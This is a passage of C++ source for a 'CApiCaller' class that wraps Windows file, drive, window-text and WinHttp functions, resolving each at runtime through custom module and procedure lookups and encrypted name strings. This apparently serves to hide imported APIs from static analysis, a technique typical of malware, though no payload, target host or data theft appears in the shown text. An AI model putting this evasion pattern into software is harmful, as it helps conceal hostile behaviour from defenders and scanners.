						DWORD dwCreationDisposition, DWORD dwFlagsAndAttributes,HANDLE hTemplateFile )
{
	HANDLE hRet = 0;

	if (m_pCreateFileW == 0)
	{
		gCryString(KERNEL32);
		HMODULE hKernel32 = MyGetModuleHandle((LPCTSTR)g_strKERNEL32);

		gCryString(FnCreateFileW);
		m_pCreateFileW = (pCreateFileW)MyGetProcAddress(hKernel32, (char*)g_strFnCreateFileW);
	}

	hRet = (*m_pCreateFileW)(lpFileName, dwDesiredAccess, dwShareMode, lpSecurityAttributes,dwCreationDisposition, dwFlagsAndAttributes, hTemplateFile);

	return hRet;
}


//.*=================================================================================
//.Func: SetFilePointer
//.Desc:
//.
DWORD CApiCaller::SetFilePointer(HANDLE hFile,LONG lDistanceToMove,PLONG lpDistanceToMoveHigh,DWORD dwMoveMethod)
{
	DWORD dwRet = 0;

	if (m_pSetFilePointer == 0)
	{
		gCryString(KERNEL32);
		HMODULE hKernel32 = MyGetModuleHandle((LPCTSTR)g_strKERNEL32);

		gCryString(FnSetFilePointer);
		m_pSetFilePointer = (pSetFilePointer)MyGetProcAddress(hKernel32, (char*)g_strFnSetFilePointer);
	}

	dwRet = (*m_pSetFilePointer)(hFile,lDistanceToMove,lpDistanceToMoveHigh,dwMoveMethod);

	return dwRet;
}


//.*=================================================================================
//.Func: WriteFile
//.Desc:
//.
BOOL CApiCaller::WriteFile(HANDLE hFile,LPCVOID lpBuffer,DWORD nNumberOfBytesToWrite,LPDWORD lpNumberOfBytesWritten,LPOVERLAPPED lpOverlapped)
{
	BOOL bRet = 0;

	if (m_pWriteFile == 0)
	{
		gCryString(KERNEL32);
		HMODULE hKernel32 = MyGetModuleHandle((LPCTSTR)g_strKERNEL32);

		gCryString(FnWriteFile);
		m_pWriteFile = (pWriteFile)MyGetProcAddress(hKernel32, (char*)g_strFnWriteFile);
	}

	bRet = (*m_pWriteFile)(hFile,lpBuffer,nNumberOfBytesToWrite,lpNumberOfBytesWritten,lpOverlapped);

	return bRet;
}

//.*=================================================================================
//.Func: GetLogicalDrives
//.Desc:
//.
DWORD CApiCaller::GetLogicalDrives()
{
	DWORD dwRet = 0;

	if (m_pGetLogicalDrives == 0)
	{
		gCryString(KERNEL32);
		HMODULE hKernel32 = MyGetModuleHandle((LPCTSTR)g_strKERNEL32);

		gCryString(FnGetLogicalDrives);
		m_pGetLogicalDrives = (pGetLogicalDrives)MyGetProcAddress(hKernel32, (char*)g_strFnGetLogicalDrives);
	}

	dwRet = (*m_pGetLogicalDrives)();

	return dwRet;
}

//.*=================================================================================
//.Func: GetDriveTypeW
//.Desc:
//.
UINT CApiCaller::GetDriveTypeW(LPCWSTR lpRootPathName)
{
	UINT nRet = 0;

	if (m_pGetDriveTypeW == 0)
	{
		gCryString(KERNEL32);
		HMODULE hKernel32 = MyGetModuleHandle((LPCTSTR)g_strKERNEL32);

		gCryString(FnGetDriveTypeW);
		m_pGetDriveTypeW = (pGetDriveTypeW)MyGetProcAddress(hKernel32, (char*)g_strFnGetDriveTypeW);
	}

	nRet = (*m_pGetDriveTypeW)(lpRootPathName);

	return nRet;
}


//.*=================================================================================
//.Func: GetWindowTextW
//.Desc:
//.
int CApiCaller::GetWindowTextW(HWND hWnd, LPWSTR lpString,int nMaxCount)
{
	UINT nRet = 0;

	if (m_pGetWindowTextW == 0)
	{
		gCryString(user32);
		HMODULE hUser32 = MyGetModuleHandle((LPCTSTR)g_struser32);

		gCryString(FnGetWindowTextW);
		m_pGetWindowTextW = (pGetWindowTextW)MyGetProcAddress(hUser32, (char*)g_strFnGetWindowTextW);
	}

	nRet = (*m_pGetWindowTextW)(hWnd, lpString, nMaxCount);

	return nRet;
}


//.*=================================================================================
//.Func: WinHttpOpen
//.Desc:
//.
HINTERNET CApiCaller::WinHttpOpen(LPCWSTR pszAgentW,DWORD dwAccessType,LPCWSTR pszProxyW,LPCWSTR pszProxyBypassW,DWORD dwFlags)
{
	HINTERNET hRet = 0;

	if (m_pWinHttpOpen == 0)
	{
		gCryString(Winhttp);
		HMODULE hWinhttp = MyGetModuleHandle((LPCTSTR)g_strWinhttp);

		gCryString(FnWinHttpOpen);
		m_pWinHttpOpen = (pWinHttpOpen)MyGetProcAddress(hWinhttp, (char*)g_strFnWinHttpOpen);
	}

	hRet = (*m_pWinHttpOpen)(pszAgentW,dwAccessType,pszProxyW,pszProxyBypassW,dwFlags);

	return hRet;
}


//.*=================================================================================
//.Func: WinHttpOpen
//.Desc:
//.
BOOL CApiCaller::WinHttpCrackUrl(__in_ecount(dwUrlLength) LPCWSTR pwszUrl, __in DWORD dwUrlLength,__in DWORD dwFlags, __inout LPURL_COMPONENTS lpUrlComponents)
{
	BOOL bRet = 0;

	if (m_pWinHttpCrackUrl == 0)
	{
		gCryString(Winhttp);
		HMODULE hWinhttp = MyGetModuleHandle((LPCTSTR)g_strWinhttp);

		gCryString(FnWinHttpCrackUrl);
		m_pWinHttpCrackUrl = (pWinHttpCrackUrl)MyGetProcAddress(hWinhttp, (char*)g_strFnWinHttpCrackUrl);
	}

	bRet = (*m_pWinHttpCrackUrl)(pwszUrl, dwUrlLength,dwFlags, lpUrlComponents);

	return bRet;
}

//.*=================================================================================
//.Func: WinHttpConnect
//.Desc:
//.
HINTERNET CApiCaller::WinHttpConnect(IN HINTERNET hSession, IN LPCWSTR pswzServerName, IN INTERNET_PORT nServerPort, IN DWORD dwReserved)
{
	HINTERNET hRet = 0;

	if (m_pWinHttpConnect == 0)
	{
		gCryString(Winhttp);
		HMODULE hWinhttp = MyGetModuleHandle((LPCTSTR)g_strWinhttp);

		gCryString(FnWinHttpConnect);
		m_pWinHttpConnect = (pWinHttpConnect)MyGetProcAddress(hWinhttp, (char*)g_strFnWinHttpConnect);
	}

	hRet = (*m_pWinHttpConnect)(hSession, pswzServerName, nServerPort, dwReserved);

	return hRet;
}


//.*=================================================================================
//.Func: WinHttpOpenRequest
//.Desc:
//.
HINTERNET CApiCaller::WinHttpOpenRequest(IN HINTERNET hConnect,
										 IN LPCWSTR pwszVerb,
										 IN LPCWSTR pwszObjectName,
										 IN LPCWSTR pwszVersion,
										 IN LPCWSTR pwszReferrer OPTIONAL,
										 IN LPCWSTR FAR * ppwszAcceptTypes OPTIONAL,
										 IN DWORD dwFlags)
{
	HINTERNET hRet = 0;

	if (m_pWinHttpOpenRequest == 0)
	{
		gCryString(Winhttp);
		HMODULE hWinhttp = MyGetModuleHandle((LPCTSTR)g_strWinhttp);

		gCryString(FnWinHttpOpenRequest);
		m_pWinHttpOpenRequest = (pWinHttpOpenRequest)MyGetProcAddress(hWinhttp, (char*)g_strFnWinHttpOpenRequest);
	}

	hRet = (*m_pWinHttpOpenRequest)(hConnect,pwszVerb,pwszObjectName,pwszVersion,pwszReferrer,ppwszAcceptTypes ,dwFlags);

	return hRet;
}



//.*=================================================================================
//.Func: WinHttpSendRequest
//.Desc:
//.
BOOL CApiCaller::WinHttpSendRequest(IN HINTERNET hRequest,
										 IN LPCWSTR pwszHeaders OPTIONAL,
										 IN DWORD dwHeadersLength,
										 IN LPVOID lpOptional OPTIONAL,
										 IN DWORD dwOptionalLength,
										 IN DWORD dwTotalLength,
										 IN DWORD_PTR dwContext )
{
	BOOL bRet = 0;

	if (m_pWinHttpSendRequest == 0)
	{
		gCryString(Winhttp);
		HMODULE hWinhttp = MyGetModuleHandle((LPCTSTR)g_strWinhttp);

		gCryString(FnWinHttpSendRequest);
		m_pWinHttpSendRequest = (pWinHttpSendRequest)MyGetProcAddress(hWinhttp, (char*)g_strFnWinHttpSendRequest);
	}

	bRet = (*m_pWinHttpSendRequest)(hRequest, pwszHeaders ,dwHeadersLength,lpOptional, dwOptionalLength, dwTotalLength,dwContext);

	return bRet;
}


//.*=================================================================================
//.Func: WinHttpReceiveResponse
//.Desc:
//.
BOOL CApiCaller::WinHttpReceiveResponse(HINTERNET hRequest,IN LPVOID lpReserved)
{
	BOOL bRet = 0;

	if (m_pWinHttpReceiveResponse == 0)
	{
		gCryString(Winhttp);
		HMODULE hWinhttp = MyGetModuleHandle((LPCTSTR)g_strWinhttp);

		gCryString(FnWinHttpReceiveResponse);
		m_pWinHttpReceiveResponse = (pWinHttpReceiveResponse)MyGetProcAddress(hWinhttp, (char*)g_strFnWinHttpReceiveResponse);
	}

	bRet = (*m_pWinHttpReceiveResponse)(hRequest,lpReserved);

	return bRet;
}


//.*=================================================================================
//.Func: WinHttpCloseHandle
//.Desc:
//.
BOOL CApiCaller::WinHttpCloseHandle(HINTERNET hRequest)
{
	BOOL bRet = 0;

	if (m_pWinHttpCloseHandle == 0)
	{
		gCryString(Winhttp);
		HMODULE hWinhttp = MyGetModuleHandle((LPCTSTR)g_strWinhttp);

		gCryString(FnWinHttpCloseHandle);
		m_pWinHttpCloseHandle = (pWinHttpCloseHandle)MyGetProcAddress(hWinhttp, (char*)g_strFnWinHttpCloseHandle);
	}

	bRet = (*m_pWinHttpCloseHandle)(hRequest);

	return bRet;
}


			
//.EOF
